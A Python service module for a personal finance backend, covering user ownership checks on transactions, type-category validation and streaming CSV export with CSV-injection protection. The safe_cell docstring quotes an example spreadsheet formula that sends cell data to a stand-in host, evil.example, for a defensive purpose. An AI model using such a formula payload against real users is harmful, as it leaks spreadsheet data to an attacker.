"""
TransactionService: business rules for transactions.

Rules that need the DATABASE (Pydantic can't check them):
  1. The category must exist AND belong to the logged-in user.
  2. The account must exist AND belong to the logged-in user.
  3. The transaction's type must match its category's type:
     an EXPENSE can't be filed under "Salary" (INCOME).
     (The Android app never checked this.)
Breaking one of them answers 422 with a readable message. The checks live
in app/services/rules.py, shared with recurring transactions (Phase 6).

Why check ownership of categoryId / accountId? Without it, a user could
send ANOTHER user's category id and attach their transaction to it - an
ownership bug even though they can't READ that category. Every id that
comes from the client must be checked, not only the id in the URL.
"""

import csv
import io
import uuid
from collections.abc import Iterator
from datetime import UTC, datetime
from zoneinfo import ZoneInfo

from sqlalchemy.orm import Session

from app.core.exceptions import NotFoundError
from app.models import Transaction, User
from app.repositories import TransactionRepository
from app.schemas import (
    TransactionCreate,
    TransactionFilters,
    TransactionListResponse,
    TransactionMatchFilters,
    TransactionUpdate,
)
from app.services.rules import ensure_type_matches_category, get_own_account, get_own_category


class TransactionService:
    def __init__(self, db: Session, user: User):
        self.db = db
        self.user = user
        self.transaction_repository = TransactionRepository(db)

    # ------------------------------------------------------------------ READ

    def list_transactions(self, filters: TransactionFilters) -> TransactionListResponse:
        items = self.transaction_repository.list_transactions(self.user.id, filters)
        total = self.transaction_repository.count_transactions(self.user.id, filters)
        return TransactionListResponse(items=items, total=total, limit=filters.limit, offset=filters.offset)

    def get_transaction(self, transaction_id: uuid.UUID) -> Transaction:
        transaction = self.transaction_repository.get_by_id(self.user.id, transaction_id)
        if transaction is None:
            raise NotFoundError(f"Transaction {transaction_id} was not found.")
        return transaction

    # ----------------------------------------------------------------- WRITE

    def create_transaction(self, data: TransactionCreate) -> Transaction:
        category = get_own_category(self.db, self.user, data.category_id)
        account = get_own_account(self.db, self.user, data.account_id)
        ensure_type_matches_category(data.type, category)

        occurred_at = data.occurred_at
        if occurred_at is None:
            occurred_at = datetime.now(UTC)  # "now", if the client didn't say when

        transaction = Transaction(
            user_id=self.user.id,
            category_id=category.id,
            account_id=account.id,
            title=data.title,
            amount=data.amount,
            type=data.type,
            occurred_at=occurred_at,
            note=data.note,
        )
        self.transaction_repository.add(transaction)
        self.db.commit()
        self.db.refresh(transaction)
        return transaction

    def update_transaction(self, transaction_id: uuid.UUID, data: TransactionUpdate) -> Transaction:
        transaction = self.get_transaction(transaction_id)
        changes = data.model_dump(exclude_unset=True)

        # Work out the FINAL category and type (changed or not), then check
        # that they still fit together. Changing only the type, or only the
        # category, must not create a mismatch.
        new_category_id = changes.get("category_id") or transaction.category_id
        new_type = changes.get("type") or transaction.type
        category = get_own_category(self.db, self.user, new_category_id)
        ensure_type_matches_category(new_type, category)

        if changes.get("account_id") is not None:
            get_own_account(self.db, self.user, changes["account_id"])

        for field_name, new_value in changes.items():
            if field_name == "note":
                setattr(transaction, "note", new_value)  # note is optional: null clears it
                continue
            if new_value is None:
                continue  # required columns: an explicit null is ignored
            setattr(transaction, field_name, new_value)

        self.db.commit()
        self.db.refresh(transaction)  # new updated_at, and the (possibly new) account
        return transaction

    def delete_transaction(self, transaction_id: uuid.UUID) -> None:
        transaction = self.get_transaction(transaction_id)
        self.transaction_repository.delete(transaction)
        self.db.commit()

    # ---------------------------------------------------------------- EXPORT

    def export_csv(self, filters: TransactionMatchFilters) -> Iterator[str]:
        """
        The matching transactions as CSV text, produced PIECE BY PIECE (Phase 7).

        This is a GENERATOR: each `yield` hands one chunk to StreamingResponse,
        which sends it to the client straight away. The first rows are on their
        way before the last ones are even read from the database.

            date,title,type,amount,currency,category,account,note,id
            2026-11-05 17:00,Grocery market,EXPENSE,84.20,USD,Food,Cash,,9f1c...

        Choices worth knowing:
          - Dates in the USER'S time zone ("2026-11-05 17:00"): the file is
            for humans and spreadsheets, not for another API.
          - Amounts as plain decimal text ("84.20"), never floats.
          - A UTF-8 BOM first, so Excel shows "Café" and Urdu text correctly.
          - Text cells are protected against CSV INJECTION (see safe_cell).
          - Rows are batched (CHUNK_ROWS per yield): one network write per row
            would be slow, one write for everything would defeat streaming.
        """
        zone = ZoneInfo(self.user.time_zone)
        buffer = io.StringIO()
        writer = csv.writer(buffer)

        yield "\ufeff"  # BOM: tells Excel "this file is UTF-8"
        writer.writerow(["date", "title", "type", "amount", "currency", "category", "account", "note", "id"])

        rows_in_buffer = 0
        for row in self.transaction_repository.stream_for_export(self.user.id, filters):
            writer.writerow(
                [
                    row.occurred_at.astimezone(zone).strftime("%Y-%m-%d %H:%M"),
                    safe_cell(row.title),
                    row.type,
                    f"{row.amount:.2f}",
                    row.currency,
                    safe_cell(row.category_name),
                    safe_cell(row.account_name),
                    safe_cell(row.note or ""),
                    row.id,
                ]
            )
            rows_in_buffer = rows_in_buffer + 1
            if rows_in_buffer >= CHUNK_ROWS:
                yield buffer.getvalue()
                buffer.seek(0)
                buffer.truncate(0)  # empty the buffer and reuse it
                rows_in_buffer = 0

        yield buffer.getvalue()  # the last, partly filled chunk (or just the header)


CHUNK_ROWS = 200

# A spreadsheet treats a cell starting with one of these as a FORMULA.
FORMULA_STARTERS = ("=", "+", "-", "@", "\t", "\r")


def safe_cell(text: str) -> str:
    """
    CSV INJECTION protection (OWASP). A transaction titled
        =HYPERLINK("http://evil.example?d="&A1, "Click")
    would run as a formula when the CSV is opened in Excel. Putting a
    single quote in front makes the spreadsheet show it as plain text.
    """
    if text.startswith(FORMULA_STARTERS):
        return "'" + text
    return text

